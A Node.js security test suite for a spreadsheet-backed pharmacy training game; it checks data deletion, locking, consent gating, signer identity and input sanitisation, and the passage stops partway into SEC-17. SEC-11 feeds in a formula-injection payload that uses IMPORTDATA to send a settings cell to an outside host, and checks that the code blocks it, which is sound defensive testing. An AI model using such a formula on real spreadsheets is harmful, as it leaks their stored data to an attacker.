// 第二遍審查（SEC-01～21）：刪除不留痕、同時刪除帳號、讀取量、反推、告知書門檻、簽核身分、分檔貼上、輸入檢查。模擬環境，不含關卡內容。
'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const crypto = require('node:crypto');
const { ROOT, SKIP, base, isles, call, login, user, rowsOf, allText, list } = require('./harness/isles_env.cjs');
const code = (r) => (r.ok ? 'OK' : r.error.code);
const plain = (x) => JSON.parse(JSON.stringify(x));
const T = (name, fn) => test(name, { skip: SKIP }, fn);
const S = 'E1-SBP2', DEL = { confirm: 'DELETE' };
const colOf = (gas, name, h) => gas.ctx.pqTbl_(name).col(h);
const cell = (gas, name, i, h) => rowsOf(gas, name)[i][colOf(gas, name, h)];
const setCell = (gas, id, col, v) => { const t = gas.ctx.pqTbl_('關卡'); gas.ctx.pqSetCell_(t, t.rows.findIndex((r) => r[0] === id), col, v); };
const where = (gas, me) => gas.ss.getSheets().filter((s) => JSON.stringify(s.data).includes(me)).map((s) => s.name);
const pid = (u) => u('exportMyData').data.person.person_id;
// 進鎖的那一刻插入一件事（模擬剛好同時發生）
const atLock = (gas, fn) => { const C = gas.ctx, real = C.LockService.getScriptLock; C.LockService.getScriptLock = () => ({ waitLock() { C.LockService.getScriptLock = real; fn(); }, releaseLock() {} }); };
// 選單對話框：記下說了什麼，一律按 answer
const ui = (gas, answer) => { const said = []; gas.ctx.SpreadsheetApp.getUi = () => ({ ButtonSet: { OK: 'OK', OK_CANCEL: 'OC' }, Button: { OK: 'OK' }, alert: (t, m, b) => { said.push(t + '｜' + m); return b === 'OC' ? answer || 'OK' : 'OK'; } }); return said; };

T('SEC-01a 刪到一半失敗：還登入得了、再按一次就刪完；「工作階段」「人員」最後才刪', () => {
  const gas = isles(), C = gas.ctx, u = user(gas, 'u1'); u.run(S, 1); u('setIsleTask', { station: S, state: '試試' }); const me = pid(u);
  const real = C.pqWipe_; C.pqWipe_ = (n, ...a) => { if (n === '帶回工作') throw new Error('Service timed out: Spreadsheets'); return real(n, ...a); };
  assert.equal(code(u('deleteMyData', DEL)), 'ERR_SYSTEM'); assert.ok(where(gas, me).includes('人員') && where(gas, me).includes('工作階段'));
  C.pqWipe_ = real; assert.equal(code(u('deleteMyData', DEL)), 'OK'); assert.deepEqual(where(gas, me), []);
  assert.equal(rowsOf(gas, '稽核').filter((r) => r.includes('DELETE_PERSON')).length, 1);
});

T('SEC-01b 每日清除：主人已不在「人員」的列一律清掉，含封存與舊分頁；別人的不動；「人員」全空時不動；簽核列不動', () => {
  const gas = isles(), C = gas.ctx, u = user(gas, 'u1'), v = user(gas, 'u2', '教師'); u.run(S, 1); v.run(S, 1); v.sign('E2-PC1', '同意', '藥師甲');
  const ghost = 'p1_' + 'e'.repeat(64), add = (n, o) => C.pqAppend_(C.pqTbl_(n), o);
  add('關卡紀錄', { run_id: 'RN-ghost', person_id: ghost }); add('關卡紀錄封存', { run_id: 'RN-old', person_id: ghost }); add('關卡摘要', { person_id: ghost, station_id: S }); add('帶回工作', { person_id: ghost, station_id: S }); add('重播分享', { share_id: 'S-X', person_id: ghost, status: '有效', expires_at: '2099-01-01T00:00:00Z' });
  add('便條', { note_id: 'NT-1', to_person: ghost, from_person: pid(v) }); add('嘗試', { attempt_id: 'AT-1', person_id: ghost }); add('任務卡', { task_card_id: 'TC-1', person_id: ghost }); add('工作階段', { record_type: 'session', person_id: ghost, issued_at: new Date().toISOString() });
  setCell(gas, 'E2-PC5', 'A_person', ghost);
  const r = C.pqPurgeExpired_(); assert.equal(r.orphans, 9); assert.deepEqual(where(gas, ghost), ['關卡'], '簽核列不在清除範圍');
  assert.equal(rowsOf(gas, '關卡紀錄').length, 2); assert.equal(rowsOf(gas, '嘗試').length, 0); assert.equal(code(u('getIsles')), 'OK'); assert.equal(C.pqPurgeExpired_().orphans, 0);
  const rs = gas.ss.getSheetByName('關卡紀錄'); assert.ok(!rs.data.slice(1, rs.getLastRow()).some((x) => x.every((y) => y === '')), '空白列也收掉');
  gas.ss.getSheetByName('人員').data.splice(1); assert.equal(C.pqPurgeExpired_().orphans, 0); assert.equal(rowsOf(gas, '關卡紀錄').length, 2, '「人員」被誤清空時不跟著全刪');
});

T('SEC-02 正在送出的那一刻帳號被刪：六種寫入都拒絕，不留下任何代碼；停用的帳號也不寫', () => {
  for (const act of ['submitRun', 'setIsleTask', 'shareRun', 'revokeRunShare', 'reportIsle', 'addRunNote', 'signRule', 'submitAttempt']) {
    const gas = isles(), u = user(gas, 'u1', '教師'), t = user(gas, 't', '教師'), run = u.run(S, 1).data, sh = u('shareRun', { run_id: run.run_id }).data.share_id, me = pid(u);
    atLock(gas, () => gas.ctx.pqDeletePerson_(me, 'SELF'));
    const r = { submitRun: () => u.run(S, 2), setIsleTask: () => u('setIsleTask', { station: S, state: '試試' }), shareRun: () => u('shareRun', { run_id: run.run_id }), revokeRunShare: () => u('revokeRunShare', { share_id: sh }), reportIsle: () => u('reportIsle', { station: S, kind: '來源過期', seed: 1 }),
      addRunNote: () => t('addRunNote', { share_id: sh, text: '嗨' }), signRule: () => u.sign('E2-PC1', '同意', '藥師甲'), submitAttempt: () => u('submitAttempt', { case_key: 'TST-1@1', actions: ['CHK', 'OK'], idempotency_key: 'idem-0001' }) }[act]();
    assert.equal(code(r), act === 'addRunNote' ? 'ERR_NOT_FOUND' : 'ERR_ACCOUNT_DISABLED', act); assert.deepEqual(where(gas, me), [], act);
  }
  const gas = isles(), u = user(gas, 'u1'); atLock(gas, () => gas.ctx.pqSetCell_(gas.ctx.pqTbl_('人員'), 0, 'account_status', 'REVOKED')); assert.equal(code(u.run(S, 1)), 'ERR_ACCOUNT_DISABLED'); assert.equal(rowsOf(gas, '關卡紀錄').length, 0);
});

T('SEC-03a 紀錄 3 萬列時：打開島上不讀「關卡紀錄」；送出只讀一欄、鎖內很少；從不整張讀 log_json；匯出與刪除只碰自己的列', () => {
  const gas = isles(), C = gas.ctx, u = user(gas, 'u1'), t = user(gas, 't', '教師'), me = pid(u); for (let s = 0; s < 3; s++) u.run(S, s);
  const sh = gas.ss.getSheetByName('關卡紀錄'), row = sh.data[1], N = 30000, L = colOf(gas, '關卡紀錄', 'log_json') + 1;
  for (let i = 0; i < N; i++) { const r = row.slice(); r[0] = 'RN-' + String(i).padStart(12, '0'); r[1] = i % 400 === 0 ? me : 'p1_' + String(i % 80).padStart(64, '0'); r[3] = String(1000 + i); r[15] = 'kk-' + i; sh.data.push(r); } sh.maxRows = sh.data.length;
  const proto = Object.getPrototypeOf(sh.getRange(1, 1)), gv = proto.getValues; let cells = 0, big = 0, lock = 0, inLock = false, calls = 0;
  proto.getValues = function () { if (this.sheet === sh) { calls++; cells += this.nr * this.nc; if (this.r > 1 && this.c <= L && this.c + this.nc > L) big += this.nr; if (inLock) lock += this.nr * this.nc; } return gv.call(this); };
  const real = C.LockService.getScriptLock; C.LockService.getScriptLock = () => ({ waitLock() { inLock = true; }, releaseLock() { inLock = false; } });
  const go = (f) => { cells = big = lock = calls = 0; const r = f(); assert.equal(r.ok, true, JSON.stringify(r.error)); return r; };
  try {
    go(() => u('getIsles')); assert.equal(cells, 0);
    const r = go(() => u.run(S, 9)); assert.ok(cells < N * 1.1, '送出讀了 ' + cells); assert.ok(lock <= 40, '鎖內讀了 ' + lock); assert.equal(big, 0);
    go(() => u('shareRun', { run_id: r.data.run_id })); assert.ok(big <= 1);
    go(() => t('getIsleBoard')); assert.equal(cells, 0);
    const ex = go(() => u('exportMyData')); assert.equal(ex.data.isles.runs.length, 3 + 75 + 1); assert.ok(big <= 90, '匯出讀了 ' + big + ' 列大欄位');
    const d = go(() => u('deleteMyData', DEL)); assert.equal(d.data.deleted['關卡紀錄'], 79); assert.equal(big, 0); assert.ok(calls <= 4, '刪除只讀幾次：' + calls);
  } finally { proto.getValues = gv; C.LockService.getScriptLock = real; }
  assert.deepEqual(where(gas, me), []); assert.equal(rowsOf(gas, '關卡紀錄').length, N - 75);
  C.pqDropBlank_('關卡紀錄'); assert.equal(sh.getLastRow(), N - 75 + 1);
});

T('SEC-03b 摘要：和紀錄一致；選單 17 由紀錄重算出同一份；寫到一半斷掉，重送時補上', () => {
  const gas = isles(), C = gas.ctx, K = C.PQIsles, u = user(gas, 'u1'), v = user(gas, 'u2'), said = ui(gas);
  u.run(S, 1); u.run(S, 1); u.run(S, 2, K.ST[S].bad(2, {})[0]); u.run('E2-PC1', 5); v.run(S, 1); v.run(S, 3, null, { sim_sha: '0'.repeat(12) });
  const m = u('getIsles').data; assert.equal(m.used_today, 4); assert.equal(m.mine[S].run_n, 3); assert.equal(m.mine[S].good_n, 2); assert.equal(m.mine[S].ends.length, 2); assert.equal(m.mine[S].ok, true); assert.equal(v('getIsles').data.used_today, 2);
  const snap = () => rowsOf(gas, '關卡摘要').map(String).sort(), before = snap(); assert.equal(before.length, 3);
  C.pqMenuIslesRebuild(); assert.match(said.at(-1), /看過 6 局，整理成 3 列/); assert.deepEqual(snap(), before);
  gas.ss.getSheetByName('關卡摘要').data.splice(1); assert.deepEqual(u('getIsles').data.mine, {}); C.pqMenuIslesRebuild(); assert.deepEqual(snap(), before);
  gas.ss.getSheetByName('關卡摘要').data.splice(1); assert.equal(plain(C.pqIslesSetup_(false)).todo.join(), '用現有的「關卡紀錄」算出「關卡摘要」'); C.pqIslesSetup_(true); assert.deepEqual(snap(), before);
  const real = C.pqSumPut_, k = { idempotency_key: 'half-way-01' }; C.pqSumPut_ = () => { throw new Error('timeout'); }; assert.equal(code(u.run(S, 8, null, k)), 'ERR_SYSTEM'); C.pqSumPut_ = real;
  assert.equal(u('getIsles').data.mine[S].run_n, 3); assert.equal(u.run(S, 8, null, k).data.duplicate, true); assert.equal(u('getIsles').data.mine[S].run_n, 4); assert.equal(rowsOf(gas, '關卡紀錄').length, 7); u.run(S, 8, null, k); assert.equal(u('getIsles').data.mine[S].run_n, 4, '補過就不再加');
});

T('SEC-03c 封存：只搬超過 30 天的、可重按、寫不完整就不刪；封存後畫面、分享、匯出、刪除、重算都還涵蓋', () => {
  const gas = isles(), C = gas.ctx, u = user(gas, 'u1'), v = user(gas, 'u2'), t = user(gas, 't', '教師'), said = ui(gas), K = C.PQIsles;
  C.pqMenuIslesArchive(); assert.match(said.at(-1), /沒有超過 30 天/);
  const ids = [1, 2, 3].map((s) => u.run(S, s).data.run_id); v.run(S, 1); const rt = C.pqTbl_('關卡紀錄'), old = new Date(Date.now() - 40 * 864e5).toISOString().slice(0, 10);
  [0, 1, 3].forEach((i) => C.pqSetCell_(rt, i, 'created_day', old)); C.pqSumRebuild_(); const keep = JSON.stringify(u('getIsles').data.mine);
  const put = C.pqPutText_; C.pqPutText_ = (g, r, o) => put(g, r, o.slice(1)); C.pqMenuIslesArchive(); assert.match(said.at(-1), /沒有寫完整/); assert.equal(rowsOf(gas, '關卡紀錄').length, 4); C.pqPutText_ = put;
  C.pqMenuIslesArchive(); assert.match(said.at(-2), /搬到同一個檔案/); assert.match(said.at(-1), /搬了 2 局/); assert.equal(rowsOf(gas, '關卡紀錄').length, 2, '中間還有新的，後面的舊列等下次'); assert.equal(rowsOf(gas, '關卡紀錄封存').length, 2);
  assert.equal(JSON.stringify(u('getIsles').data.mine), keep); C.pqSumRebuild_(); assert.equal(JSON.stringify(u('getIsles').data.mine), keep);
  const sid = u('shareRun', { run_id: ids[0] }).data.share_id; assert.equal(t('openSharedRun', { share_id: sid }).data.seed, 1); assert.equal(u('exportMyData').data.isles.runs.length, 3);
  assert.equal(u.run(S, 1).data.rewound, true, '封存後仍認得走過的題'); const me = pid(u); u('deleteMyData', DEL); assert.deepEqual(where(gas, me), []);
  assert.equal(C.pqIslesStatus_().includes('超過約 2 萬列時'), true); C.PQ_ISLE_BIG = 0; assert.match(C.pqIslesStatus_(), /請找離峰時間按選單 18/); assert.ok(K);
});

T('SEC-04 彙整不能反推：10 人全走到同一個結局時不講是哪一個；多一個人走過，數字不動', () => {
  const gas = isles(), K = gas.ctx.PQIsles, t = user(gas, 't', '教師'), see = () => t('getIsleBoard').data.stations.find((x) => x.station === S), bad = K.ST[S].bad(3, {})[0];
  for (let i = 0; i < 10; i++) user(gas, 'p' + i).run(S, 3, bad);
  assert.deepEqual(see(), { station: S, status: 'VALID', people: 10, ok_people: null, top_end: null }); const a = JSON.stringify(t('getIsleBoard').data);
  user(gas, 'x').run(S, 3); assert.equal(JSON.stringify(t('getIsleBoard').data), a); gas.ss.getSheetByName('彙整快照').data.splice(1); assert.equal(see().people, 10, '重算也看不出多了一位');
});

T('SEC-05 登入門檻：公告第 3 版、只核准到第 2 版時不開；門檻空白或填錯當 3；同意過的版本也要夠新，但登出、匯出、刪除仍可用', () => {
  const gas = base({ notice: '3', approved: '2' }), info = () => call(gas, 'publicInfo', {}).data; assert.equal(info().login_open, false); assert.equal(login(gas, 'u1', '', '2').error.code, 'ERR_NOT_AVAILABLE');
  assert.match(gas.ctx.pqGate_(gas.ctx.pqSettings_()).unmet.map((x) => x.label).join(), /第 3 版以上/);
  gas.setSetting('privacy_approved_version', '3'); assert.equal(info().login_open, true); const r = login(gas, 'u1', '', '3'); assert.equal(r.ok, true);
  const L = gas.ctx.PQLearnerCore; assert.deepEqual(['', undefined, 'abc', '0', '-1', '3.5', '2', '10'].map((x) => L.noticeMin({ login_notice_min: x })), [3, 3, 3, 3, 3, 3, 2, 10]); assert.equal(L.noticeEnough({}, '草稿'), false);
  const g2 = isles(), u = user(g2, 'u1'); g2.ctx.pqSetCell_(g2.ctx.pqTbl_('人員'), 0, 'consent_policy_version', '2');
  assert.equal(code(u('getBootstrap')), 'ERR_SESSION_CONSENT'); assert.equal(code(u('exportMyData')), 'OK'); assert.equal(code(u('deleteMyData', DEL)), 'OK');
  const g3 = isles(), w = user(g3, 'u1'); g3.setSetting('login_notice_min', '5'); assert.equal(code(w('getBootstrap')), 'ERR_NOT_AVAILABLE');
});

T('SEC-06 紙島關著（整版退回時的狀態）：匯出仍含紙島紀錄，刪除仍全部清掉', () => {
  const gas = isles(), u = user(gas, 'u1'); u.run(S, 1); const me = pid(u); assert.equal(gas.ctx.pqIslesSwitch_(false).ok, true);
  assert.equal(code(u('getIsles')), 'ERR_NOT_AVAILABLE'); assert.equal(u('exportMyData').data.isles.runs.length, 1); assert.equal(code(u('deleteMyData', DEL)), 'OK'); assert.deepEqual(where(gas, me), []);
});

T('SEC-07 簽核身分：只有授權名單裡有效的教師或管理者能簽；同一個信箱不能簽兩格；代號不可逆；姓名全形、空白、大小寫視為同名', () => {
  const gas = isles(), C = gas.ctx, id = 'E2-PC1', a = user(gas, 'ta', '教師'), b = user(gas, 'tb', '管理者');
  const al = (sub) => { const t = C.pqTbl_('授權名單'); return { t, i: t.rows.findIndex((r) => r[0] === sub + '@example.com') }; };
  // 用教師邀請碼登入、但不在授權名單
  const r0 = login(gas, 'tx', '教師'); C.pqSetCell_(al('tx').t, al('tx').i, '電子郵件', 'other@example.com'); assert.equal(r0.ok, true); assert.equal(code(call(gas, 'signRule', { session_token: r0.data.session_token, station: id, verdict: '同意', name: '藥師丙', sim_sha: C.PQIsles.SHA[id], view_sha: C.PQ_PACK_VIEW_SHA[id] })), 'ERR_SIGN_LIST');
  C.pqSetCell_(al('ta').t, al('ta').i, '狀態', '停用'); assert.equal(code(a.sign(id, '同意', '藥師甲')), 'ERR_SIGN_LIST', '停用後馬上不能簽'); C.pqSetCell_(al('ta').t, al('ta').i, '狀態', '啟用');
  C.pqSetCell_(al('ta').t, al('ta').i, '到期日', '2020-01-01'); assert.equal(code(a.sign(id, '同意', '藥師甲')), 'ERR_SIGN_LIST'); C.pqSetCell_(al('ta').t, al('ta').i, '到期日', '');
  C.pqSetCell_(al('ta').t, al('ta').i, '角色', '學員'); assert.equal(code(a.sign(id, '同意', '藥師甲')), 'ERR_SIGN_LIST'); C.pqSetCell_(al('ta').t, al('ta').i, '角色', '教師');
  assert.equal(a.sign(id, '同意', '王小明').data.state, '等第二位藥師');
  for (const nm of ['王 小明', '王　小明', '王小明 ']) assert.equal(code(b.sign(id, '同意', nm)), 'ERR_SAME_PERSON', nm);
  assert.equal(b.sign(id, '同意', '李大華').data.state, '兩位都同意');
  const row = rowsOf(gas, '關卡').find((r) => r[0] === id), ca = row[colOf(gas, '關卡', 'A簽核代號')], cb = row[colOf(gas, '關卡', 'B簽核代號')]; assert.match(ca, /^sg_[0-9a-f]{32}$/); assert.notEqual(ca, cb);
  assert.equal(ca, 'sg_' + crypto.createHmac('sha256', 'a'.repeat(64)).update('signer|ta@example.com').digest('hex').slice(0, 32)); assert.equal(C.pqSignerCode_(C.pqEmailKey_(' TA@Example.com '), 'a'.repeat(64)), ca, '大小寫與空白不影響');
  assert.ok(!allText(gas).replace(JSON.stringify(gas.ss.getSheetByName('授權名單').data), '').includes('ta@example.com'), '信箱不外流到其他分頁');
  // 刪帳號再回來、換名字：仍是同一個人，不能湊成兩位
  const g2 = isles(); let x = user(g2, 'one', '教師'); x.sign(id, '同意', '藥師甲'); x('deleteMyData', DEL); x = user(g2, 'one', '教師'); assert.equal(x.sign(id, '同意', '藥師乙').data.state, '等第二位藥師');
  // 直接在試算表打字、沒有代號：不算簽核
  const g3 = isles(); g3.setSetting('isles_mode', '簽核後'); Object.entries({ 'A簽核人': '甲', 'A意見': '同意', 'B簽核人': '乙', 'B意見': '同意' }).forEach(([k, v]) => setCell(g3, id, k, v)); assert.equal(user(g3, 'u')('getIsles').data.stations.find((s) => s.id === id).open, false);
  const an = user(g3, 'Al', '教師'), bn = user(g3, 'Bo', '教師'); an.sign('E2-PC5', '同意', 'Ａlice'); assert.equal(code(bn.sign('E2-PC5', '同意', 'alice')), 'ERR_SAME_PERSON');
});

const SPLIT = path.join(ROOT, 'private/分檔'), files = () => fs.readdirSync(SPLIT).filter((f) => f.endsWith('.gs')).sort();
T('SEC-08a 分檔貼上版：十個檔用任何順序載入都一樣；檔案檢查通過；登入、領包、送出都正常；單行都不超過 5 萬字元', () => {
  assert.deepEqual(files(), ['00_主檔.gs', ...[1, 2, 3, 4, 5, 6, 7, 8].map((i) => `紙島_包${i}.gs`), '紙島_規則.gs'].sort());
  files().forEach((f) => assert.ok(Math.max(...fs.readFileSync(path.join(SPLIT, f), 'utf8').split('\n').map((l) => l.length)) < 50000, f));
  const orders = [files(), files().reverse(), ...[1, 2, 3].map(() => files().map((f) => [crypto.randomInt(1e9), f]).sort((a, b) => a[0] - b[0]).map((x) => x[1]))];
  orders.forEach((o) => { const gas = isles({ files: o.map((f) => path.join(SPLIT, f)) }), u = user(gas, 'u1'); assert.deepEqual(plain(gas.ctx.pqIslesFiles_(true)), [], o.join()); assert.equal(Object.keys(u('getPack', { isle: 5 }).data.sha).length, Object.values(gas.ctx.PQ_PACK_SUM).filter((x) => x.isle === 5).length, o.join()); assert.equal(code(u.run('E8-PC1', 3)), 'OK'); });
  const one = isles({ files: [path.join(ROOT, 'private/PharmaQuest_backend.gs')] }), two = isles({ files: files().map((f) => path.join(SPLIT, f)) }); assert.equal(one.ctx.PQ_BUILD_SHA, two.ctx.PQ_BUILD_SHA); for (let i = 1; i <= 8; i++) assert.equal(user(one, 'a' + i)('getPack', { isle: i }).data.js, user(two, 'a' + i)('getPack', { isle: i }).data.js);
});

T('SEC-08b 少貼或貼錯一個檔：選單說得出是哪一個、停下來；紙島維持關閉；登入、病例、匯出、刪除不受影響', () => {
  const load = (drop) => files().filter((f) => !drop.includes(f)).map((f) => path.join(SPLIT, f));
  const gas = base({ files: load(['紙島_包5.gs']) }), said = ui(gas), C = gas.ctx, n = gas.ss.getSheets().length; C.pqMenuIslesSetup(); assert.match(said[0], /沒有執行｜少了「紙島_包5」這個檔/); assert.equal(gas.ss.getSheets().length, n);
  const u = user(gas, 'u1'); assert.equal(code(u('submitAttempt', { case_key: 'TST-1@1', actions: ['CHK', 'OK'], idempotency_key: 'idem-0001' })), 'OK'); assert.equal(u('exportMyData').data.attempts.length, 1); assert.equal(code(u('deleteMyData', DEL)), 'OK');
  assert.match(base({ files: load(['紙島_規則.gs']) }).ctx.pqIslesFiles_(true).join(), /少了「紙島_規則」/); assert.equal(base({ files: load(files().filter((f) => f !== '00_主檔.gs')) }).ctx.pqIslesFiles_(true).length, 9);
  // 啟用後才掉檔：開不了、不出錯，補回就好
  const g2 = isles(), v = user(g2, 'u1'), p5 = g2.ctx.PQ_PACKS['5']; v.run(S, 1); delete g2.ctx.PQ_PACKS['5']; assert.equal(code(v('getIsles')), 'ERR_NOT_AVAILABLE'); assert.equal(call(g2, 'publicInfo', {}).data.isles.why, '後端沒有貼齊紙島的檔案'); assert.equal(code(v('getBootstrap')), 'OK'); assert.match(g2.ctx.pqIslesSwitch_(true).error, /紙島_包5/); assert.match(g2.ctx.pqIslesStatus_(), /紙島_包5/);
  const id = Object.keys(p5)[0]; g2.ctx.PQ_PACKS['5'] = Object.assign({}, p5, { [id]: p5[id] + ' ' }); assert.match(g2.ctx.pqIslesFiles_(true).join(), new RegExp(`「紙島_包5」沒有貼完整[\\s\\S]*${id}`)); g2.ctx.PQ_PACKS['5'] = p5; assert.equal(code(v('getIsles')), 'OK');
  const k = g2.ctx.PQIsles.SHA[id]; g2.ctx.PQIsles.SHA[id] = 'abcdefabcdef'; assert.match(g2.ctx.pqIslesFiles_(true).join(), /「紙島_規則」和「00_主檔」不是同一版/); g2.ctx.PQIsles.SHA[id] = k;
});

T('SEC-10 手機直接改「設定」那一格、「關卡」那一欄：下一個請求就生效，沒有舊值卡住', () => {
  const gas = isles(), u = user(gas, 'u1'), put = (v) => { const sh = gas.ss.getSheetByName('設定'), i = sh.data.findIndex((r) => r[0] === 'isles_enabled'); sh.data[i][1] = v; };
  assert.equal(code(u('getIsles')), 'OK'); put(false); assert.equal(code(u('getIsles')), 'ERR_NOT_AVAILABLE', '試算表的勾選或布林值也認得'); assert.equal(call(gas, 'publicInfo', {}).data.isles.open, false); put(true); assert.equal(code(u('getIsles')), 'OK'); put('false'); assert.equal(code(u('getIsles')), 'ERR_NOT_AVAILABLE'); put('TRUE');
  setCell(gas, S, '開放(TRUE/FALSE)', 'false'); assert.equal(code(u.run(S, 1)), 'ERR_STATION_CLOSED'); setCell(gas, S, '開放(TRUE/FALSE)', 'TRUE'); assert.equal(code(u.run(S, 1)), 'OK');
});

T('SEC-11 公式擋下：回報的病例代號要符合格式；任何寫入開頭是 = + - @（含前面有空白、Tab、換行）都轉成全形', () => {
  const gas = base(), C = gas.ctx, u = user(gas, 'u1'), rep = (case_key) => code(u('reportProblem', { kind: '其他', case_key }));
  ['=IMPORTDATA("https://x.tw/?"&設定!B2)', '-1@1', 'TST-1', 'a b@1', ' TST-1@1', 'TST-1@1\n=1', ''].forEach((x) => assert.equal(rep(x), 'ERR_PAYLOAD', x)); assert.equal(rep('TST-1@1'), 'OK');
  [['=1', '＝1'], [' =1', ' ＝1'], ['\t+1', '\t＋1'], ['\n-1', '\n－1'], ['\u3000@x', '\u3000＠x'], ['\u200b=1', '\u200b＝1'], ['a=1', 'a=1'], ['2026-12-30', '2026-12-30'], ['', '']].forEach(([a, b]) => assert.equal(C.pqSafe_(a), b)); assert.equal(C.pqSafe_(-5), -5); assert.equal(C.pqSafe_(true), true);
  const t = C.pqTbl_('稽核'); C.pqAppend_(t, { actor: '\t=1+1', '結果': '=HYPERLINK("x")' }); const o = C.pqObj_(C.pqTbl_('稽核'), C.pqTbl_('稽核').rows.at(-1)); assert.equal(o.actor, '\t＝1+1'); assert.equal(o['結果'], '＝HYPERLINK("x")');
  C.pqSetCell_(C.pqTbl_('稽核'), C.pqTbl_('稽核').rows.length - 1, 'actor', '=2'); assert.equal(C.pqTbl_('稽核').rows.at(-1)[C.pqTbl_('稽核').col('actor')], '＝2');
  assert.equal(code(u('submitAttempt', { case_key: 'TST-1@1', actions: ['CHK', 'OK'], idempotency_key: '-12345678' })), 'ERR_PAYLOAD');
  // 唯一合法的公式寫入（建立控制台）走 setFormula，不經過這裡
  assert.equal(fs.readdirSync(path.join(ROOT, 'gas')).filter((f) => /^(?!SimCore|PackAssets)/.test(f) && fs.readFileSync(path.join(ROOT, 'gas', f), 'utf8').includes('.setFormula(')).join(), 'Seed.gs');
});

T('SEC-12 簽核要帶規則與畫面兩個指紋；少一個或舊的都不收；站關著不能簽', () => {
  const gas = isles(), C = gas.ctx, id = 'E2-PC1', a = user(gas, 'ta', '教師');
  [{ sim_sha: undefined }, { view_sha: undefined }, { view_sha: '0'.repeat(12) }, { sim_sha: '0'.repeat(12) }, { view_sha: [C.PQ_PACK_VIEW_SHA[id]] }].forEach((m) => assert.equal(code(a.sign(id, '同意', '藥師甲', m)), 'ERR_SIM_CHANGED', JSON.stringify(m)));
  const old = C.PQ_PACK_VIEW_SHA[id]; C.PQ_PACK_VIEW_SHA[id] = 'abcdefabcdef'; assert.equal(code(a.sign(id, '同意', '藥師甲', { view_sha: old })), 'ERR_SIM_CHANGED'); C.PQ_PACK_VIEW_SHA[id] = old;
  setCell(gas, id, '開放(TRUE/FALSE)', 'FALSE'); assert.equal(code(a.sign(id, '同意', '藥師甲')), 'ERR_STATION_CLOSED'); assert.equal(rowsOf(gas, '關卡').find((r) => r[0] === id)[8], ''); setCell(gas, id, '開放(TRUE/FALSE)', 'TRUE'); assert.equal(code(a.sign(id, '同意', '藥師甲')), 'OK');
});

T('SEC-13 放開鎖之前一定先把寫入送出（送出、刪除、登入、每日清除、病例交卷都一樣）', () => {
  const gas = isles(), C = gas.ctx, u = user(gas, 'u1'), seq = []; C.SpreadsheetApp.flush = () => seq.push('flush'); C.LockService.getScriptLock = () => ({ waitLock() { seq.push('lock'); }, releaseLock() { seq.push('free'); } });
  const chk = (f, what) => { seq.length = 0; f(); assert.ok(seq.includes('lock'), what); seq.forEach((x, i) => { if (x === 'free') assert.equal(seq[i - 1], 'flush', what); }); assert.equal(seq.filter((x) => x === 'lock').length, seq.filter((x) => x === 'free').length, what); };
  chk(() => u.run(S, 1), '送出'); chk(() => u('submitAttempt', { case_key: 'TST-1@1', actions: ['CHK', 'OK'], idempotency_key: 'idem-0001' }), '交卷'); chk(() => login(gas, 'u2'), '登入'); chk(() => C.pqPurgeExpired_(), '清除'); chk(() => u('deleteMyData', DEL), '刪除');
  C.SpreadsheetApp.flush = () => { throw new Error('x'); }; seq.length = 0; login(gas, 'u3'); assert.equal(seq.filter((x) => x === 'lock').length, seq.filter((x) => x === 'free').length, 'flush 出錯也要放鎖');
});

T('SEC-14 排隊逾時：登入、交卷、刪除、送出都回「等幾秒再按一次」，不是系統錯誤；原樣重送就存到，不重複', () => {
  const gas = isles(), C = gas.ctx, u = user(gas, 'u1'), real = C.LockService.getScriptLock, go = () => u('submitAttempt', { case_key: 'TST-1@1', actions: ['CHK', 'OK'], idempotency_key: 'idem-0001' });
  C.LockService.getScriptLock = () => ({ waitLock() { throw new Error('Lock timeout: another process was holding the lock for too long.'); }, releaseLock() { throw new Error('沒拿到鎖不能放'); } });
  for (const r of [go(), u('deleteMyData', DEL), u.run(S, 1), u('setIsleTask', { station: S, state: '試試' }), login(gas, 'u2')]) { assert.equal(code(r), 'ERR_BUSY'); assert.match(r.error.message, /等幾秒再按一次/); }
  C.LockService.getScriptLock = real; assert.equal(code(go()), 'OK'); assert.equal(go().data.duplicate, true); assert.equal(rowsOf(gas, '嘗試').length, 1);
  // 重算在拿鎖之前做
  const K = C.PQIsles, rp = K.replay; let locked = false, inside = 0; C.LockService.getScriptLock = () => ({ waitLock() { locked = true; }, releaseLock() { locked = false; } }); K.replay = (...a) => { if (locked) inside++; return rp(...a); }; assert.equal(code(u.run(S, 5)), 'OK'); assert.equal(inside, 0);
});

T('SEC-15 刪除時每張分頁各自判斷：少了「關卡」或任何一張，其餘照刪；分享的受領者代碼也清掉', () => {
  for (const gone of [['關卡'], ['帶回工作', '便條'], ['關卡摘要', '關卡紀錄封存'], ['進度', '盲評']]) {
    const gas = isles(), u = user(gas, 'u1'); u.run(S, 1); u('submitAttempt', { case_key: 'TST-1@1', actions: ['CHK', 'OK'], idempotency_key: 'idem-0001' }); const me = pid(u);
    gas.ctx.pqAppend_(gas.ctx.pqTbl_('分享'), { share_id: 'SH-1', '分享者person_id': 'p1_other', '受領者person_id': me });
    gone.forEach((n) => gas.ss.deleteSheet(gas.ss.getSheetByName(n))); assert.equal(code(u('exportMyData')), 'OK'); assert.equal(code(u('deleteMyData', DEL)), 'OK', gone.join()); assert.deepEqual(where(gas, me), [], gone.join());
  }
});

T('SEC-16 便條擋個資：空白、橫線、括號、全形都擋得住；日期、劑量、一般句子不誤擋；擋電子郵件', () => {
  const gas = isles(), ok = (x) => !gas.ctx.pqText_(x, 200, true).err, d = (a, b) => a + b;
  [d('12 34 ', '56 78'), d('123', '4-567'), '病歷 123 ' + '4567', '０９１２' + '３４５６７８', '(02)' + '2345-6789', '03-' + '3699721', 'A 1 2 3 4 ' + '5 6 7 8 9', '（０２）２３４５－' + '６７８９', '12\u200b34567', '1234–' + '567', 'a.b' + '@example.com', 'ａ＠ｅｘａｍｐｌｅ．ｃｏｍ', '床 [12] ' + '34567'].forEach((x) => assert.equal(ok(x), false, x));
  ['2026-12-30 再聊', '115年12月30日下午 2 點', '2026/1/5 的 CrCl 38', '先看 1200 mg，再看 800 mg', 'eGFR 45，血壓 120/80', '第 3 步問了兩次', '2026-12-30、2027-01-05 兩天都在', '請寫 @ 我'].forEach((x) => assert.equal(ok(x), true, x));
  assert.equal(ok('2026-12-30' + ' 病歷 ' + '1234567'), false, '日期旁邊的號碼仍要擋');
});

T('SEC-17 沒辦法核算的局：動作要在這一站的清單裡、文字不超過 12 字、每天最多 5 局，用自己的代碼回覆才不會卡住後面的', () => {
